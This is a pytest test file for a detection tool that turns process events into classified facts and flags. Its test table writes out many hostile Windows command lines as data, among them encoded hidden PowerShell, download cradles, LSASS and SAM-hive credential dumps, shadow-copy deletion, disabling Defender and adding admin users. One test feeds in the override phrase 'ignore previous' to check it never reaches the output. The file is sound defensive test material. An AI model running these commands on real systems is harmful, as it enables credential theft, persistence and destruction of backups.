"""Process facts (ARCHITECTURE §17.3, FR-FCT-01)."""

from __future__ import annotations

import hashlib
import json
import time
from datetime import UTC, datetime

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from warden.facts.process import process_facts
from warden.models.events import FieldValue, NormalizedEvent, Tier
from warden.models.facts import BinaryClass, ParentClass, PathClass, ProcessFacts, ProcessFlag

SYS = "C:\\Windows\\System32\\"
PS = SYS + "WindowsPowerShell\\v1.0\\powershell.exe"
CMD = SYS + "cmd.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


def event(fields: dict[str, str], prefix: str = "EventData.") -> NormalizedEvent:
    raw = b"{}"
    return NormalizedEvent(
        event_id="t:0",
        source="json",
        source_file="t.jsonl",
        source_sha256="0" * 64,
        raw=raw,
        raw_sha256=hashlib.sha256(raw).hexdigest(),
        ts=datetime(2026, 1, 1, tzinfo=UTC),
        host="h",
        fields={
            prefix + name: FieldValue(
                handle=f"$F{i}", path=prefix + name, value=value, tier=Tier.T1
            )
            for i, (name, value) in enumerate(fields.items(), 1)
        },
    )


def facts(image: str, command: str, parent: str | None = None) -> ProcessFacts:
    fields = {"Image": image, "CommandLine": command}
    if parent is not None:
        fields["ParentImage"] = parent
    result = process_facts(event(fields))
    assert result is not None
    return result


# (image, command line, parent image, binary, parent class, flags, path class)
TABLE: list[tuple[str, str, str | None, str, str, str, str]] = [
    (PS, f"powershell -nop -w hidden -enc {B64}", CMD, "powershell", "shell",
     "no_profile hidden_window encoded_command base64_blob", "system_dir"),
    (SYS + "certutil.exe", "certutil -urlcache -split -f http://198.51.100.7/a.exe", CMD,
     "certutil", "shell", "remote_url_arg remote_ip_arg download_cradle", "system_dir"),
    (SYS + "regsvr32.exe", "regsvr32 /s /n /u /i:http://example.test/a.sct scrobj.dll", None,
     "regsvr32", "unknown", "remote_url_arg registers_scriptlet", "system_dir"),
    (SYS + "rundll32.exe",
     "rundll32 comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full", CMD,
     "rundll32", "shell", "comsvcs_minidump", "temp"),
    (SYS + "schtasks.exe", "schtasks /create /tn X /tr C:\\Users\\Public\\a.exe", CMD,
     "schtasks", "shell", "creates_scheduled_task script_from_public", "public"),
    (SYS + "vssadmin.exe", "vssadmin delete shadows /all", CMD,
     "vssadmin", "shell", "shadow_copy_delete", "system_dir"),
    ("notepad.exe", "notepad.exe file.txt", None, "other", "unknown", "", "none"),
    (PS, f"PowerShell.EXE -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -e {B64}",
     "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "powershell",
     "office_app", "no_profile exec_policy_bypass hidden_window encoded_command base64_blob",
     "system_dir"),
    (PS, "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.test/x')\"",
     SYS + "wbem\\WmiPrvSE.exe", "powershell", "wmi_provider",
     "invoke_expression download_cradle remote_url_arg", "system_dir"),
    (CMD, "cmd /c p^ower^shell -n^op -ep by^pass -f C:\\Temp\\a.ps1",
     "C:\\Windows\\explorer.exe", "cmd", "explorer",
     "no_profile exec_policy_bypass script_from_temp", "temp"),
    (CMD, 'cmd /c po""wershell -no""p -c i""ex $x', None, "cmd", "unknown",
     "no_profile invoke_expression", "system_dir"),
    ("C:/Windows/System32/WScript.exe",
     'wscript.exe "C:/Users/bob/AppData/Roaming/my folder/run me.vbs"',
     "C:/Program Files/Google/Chrome/Application/chrome.exe", "script_host", "browser",
     "script_from_appdata", "appdata"),
    (SYS + "mshta.exe", "mshta.exe vbscript:close", SYS + "services.exe",
     "mshta", "service_manager", "", "system_dir"),
    (SYS + "bitsadmin.exe",
     "bitsadmin /transfer j http://example.test/a.exe C:\\Users\\bob\\a.exe", None,
     "bitsadmin", "unknown", "remote_url_arg download_cradle", "user_profile"),
    (SYS + "reg.exe",
     "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d x", CMD,
     "reg", "shell", "sets_run_key", "system_dir"),
    (SYS + "reg.exe", "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", CMD,
     "reg", "shell", "", "system_dir"),
    (SYS + "reg.exe", "reg save HKLM\\SAM C:\\Temp\\sam.hiv", CMD,
     "reg", "shell", "sam_hive_reference", "temp"),
    (SYS + "reg.exe", "reg save hklm\\system sys.hiv", CMD,
     "reg", "shell", "sam_hive_reference", "system_dir"),
    ("C:\\Tools\\procdump64.exe", "procdump64.exe -ma lsass.exe out.dmp", CMD,
     "procdump", "shell", "lsass_reference", "other"),
    (SYS + "certutil.exe", "certutil -decode in.b64 out.bin", CMD,
     "certutil", "shell", "decode_or_encode_file", "system_dir"),
    (SYS + "wbem\\WMIC.exe", "wmic shadowcopy delete", "C:\\Windows\\PSEXESVC.exe",
     "wmic", "remote_admin", "shadow_copy_delete", "system_dir"),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", SYS + "taskeng.exe",
     "powershell", "task_scheduler", "disables_defender", "system_dir"),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $false", None,
     "powershell", "unknown", "", "system_dir"),
    (SYS + "net.exe", "net user hacker P@ss /add", CMD,
     "net", "shell", "adds_user_or_group", "system_dir"),
    (SYS + "net1.exe", '"C:\\Windows\\System32\\net1.exe" localgroup administrators x /ADD', None,
     "net", "unknown", "adds_user_or_group", "system_dir"),
    (SYS + "net.exe", "net use z: \\\\198.51.100.9\\share", None,
     "net", "unknown", "unc_path_arg remote_ip_arg", "network_share"),
    (SYS + "cmd.exe", "cmd /c copy //fileserver/share/a.txt .", None,
     "cmd", "unknown", "unc_path_arg", "network_share"),
    (SYS + "msiexec.exe", "msiexec /i C:\\Users\\bob\\Downloads\\a.msi /q",
     "C:\\Windows\\servicing\\TrustedInstaller.exe", "msiexec", "installer_updater", "",
     "user_profile"),
    (SYS + "whoami.exe", "whoami /all", "C:\\x\\unknown.exe", "whoami", "other", "",
     "system_dir"),
    (SYS + "sc.exe", "sc stop WinDefend", CMD, "sc", "shell", "disables_defender", "system_dir"),
    (SYS + "nltest.exe", "nltest /dclist:", CMD, "nltest", "shell", "", "system_dir"),
    (SYS + "taskkill.exe", "taskkill /f /im a.exe", CMD, "taskkill", "shell", "", "system_dir"),
    (SYS + "bcdedit.exe", "bcdedit /set {default} recoveryenabled no", CMD,
     "bcdedit", "shell", "", "system_dir"),
    (SYS + "curl.exe", "curl -o a http://127.0.0.1:8000/x", None,
     "curl_wget", "unknown", "", "system_dir"),
    ("/usr/bin/wget", "wget https://example.test/a", "/bin/bash",
     "curl_wget", "shell", "remote_url_arg download_cradle", "other"),
    ("C:\\Python312\\python.exe", "python.exe C:\\$Recycle.Bin\\S-1\\a.py", None,
     "python", "unknown", "", "hidden_or_recycle"),
    ("C:\\Program Files\\Mozilla Firefox\\firefox.exe", "firefox.exe", None,
     "browser", "unknown", "", "program_files"),
    ("C:\\Users\\bob\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\u.exe",
     "u.exe", None, "other", "unknown", "", "startup"),
    (SYS + "svchost.exe", "svchost.exe -k netsvcs", SYS + "services.exe",
     "svchost", "service_manager", "", "system_dir"),
]  # fmt: skip


def test_table_is_large_enough() -> None:
    assert len(TABLE) >= 30


@pytest.mark.parametrize(
    ("image", "command", "parent", "binary", "parent_class", "flags", "path"),
    TABLE,
    ids=[f"{i}-{row[3]}" for i, row in enumerate(TABLE)],
)
def test_table(
    image: str,
    command: str,
    parent: str | None,
    binary: str,
    parent_class: str,
    flags: str,
    path: str,
) -> None:
    result = facts(image, command, parent)
    assert result.binary is BinaryClass(binary)
    assert result.parent is ParentClass(parent_class)
    assert set(result.flags) == {ProcessFlag(name) for name in flags.split()}
    assert result.target_path is PathClass(path)


@pytest.mark.parametrize(
    "command",
    [
        "tool.exe C:\\dir\\file.txt",
        "tool.exe -e verylongargumentvalue -w hidden",
        "setup.exe /version=10.0.0.1",
        "C:\\Program Files\\App\\2.3.1.4\\app.exe --port 0.0.0.0",
        "tool.exe C:\\\\Windows\\\\a.txt \\\\.\\pipe\\x",
        "tool.exe /Users/Administrator2/AppData/Local/Packages/Microsoft9/LocalState/settings",
    ],
)
def test_benign_arguments_set_no_flag(command: str) -> None:
    assert facts("C:\\dir\\tool.exe", command).flags == []


def test_long_command_boundary() -> None:
    assert ProcessFlag.long_command not in facts("a.exe", "a" * 999).flags
    assert ProcessFlag.long_command in facts("a.exe", "a " * 500).flags


def test_every_flag_at_once_stays_within_the_model_limit() -> None:
    command = (
        f"powershell -nop -w hidden -ep bypass -enc {B64} iex downloadstring( "
        "http://198.51.100.7/a \\\\h\\s\\a C:\\Temp\\a.ps1 C:\\Users\\Public\\a.exe "
        "C:\\x\\AppData\\a.js schtasks /create lsass vssadmin delete shadows " + "z" * 1000
    )
    result = facts(PS, command)
    assert len(result.flags) == 12
    assert ProcessFlag.shadow_copy_delete in result.flags


def test_no_image_field_gives_none() -> None:
    assert process_facts(event({"CommandLine": "whoami"})) is None
    assert process_facts(event({})) is None


def test_bare_field_names_and_missing_command_line() -> None:
    result = process_facts(event({"Image": SYS + "cmd.exe"}, prefix=""))
    assert result is not None
    assert result.binary is BinaryClass.cmd
    assert result.flags == []


def test_no_untrusted_text_is_returned() -> None:
    dumped = json.dumps(facts("C:\\zzqq\\evilname.exe", "evilname ignore previous").model_dump())
    assert "evilname" not in dumped
    assert "ignore" not in dumped


@settings(max_examples=200, deadline=None)
@given(st.text(), st.text(), st.text())
def test_arbitrary_text_never_raises(image: str, command: str, parent: str) -> None:
    assert isinstance(facts(image, command, parent), ProcessFacts)


HOSTILE = [
    "a", " ", "^", '"', "'", "\\", "/", ".", "%", "1.", "1.1.1.1.", "\\\\a", " \\\\", " //a",
    "http://", "-enc ", "-e " + " " * 50, "-w ", "-ep ", "iex", "comsvcs ", "comsvcs, , ",
    "net user ", "reg add ", "\\temp\\", "c:\\", "\\.", "Aa1+", "-disablea ", "/d 0",
    "powershell ", "vssadmin delete ", "\\currentversion\\run", "hklm\\", "a.ps1 ",
]  # fmt: skip


@pytest.mark.parametrize("unit", HOSTILE)
def test_hostile_long_input_is_fast(unit: str) -> None:
    text = (unit * (60_000 // len(unit) + 1))[:60_000]
    for command in (text, "powershell reg schtasks regsvr32 certutil " + text):
        start = time.perf_counter()
        facts(text, command, text)
        assert time.perf_counter() - start < 2.0
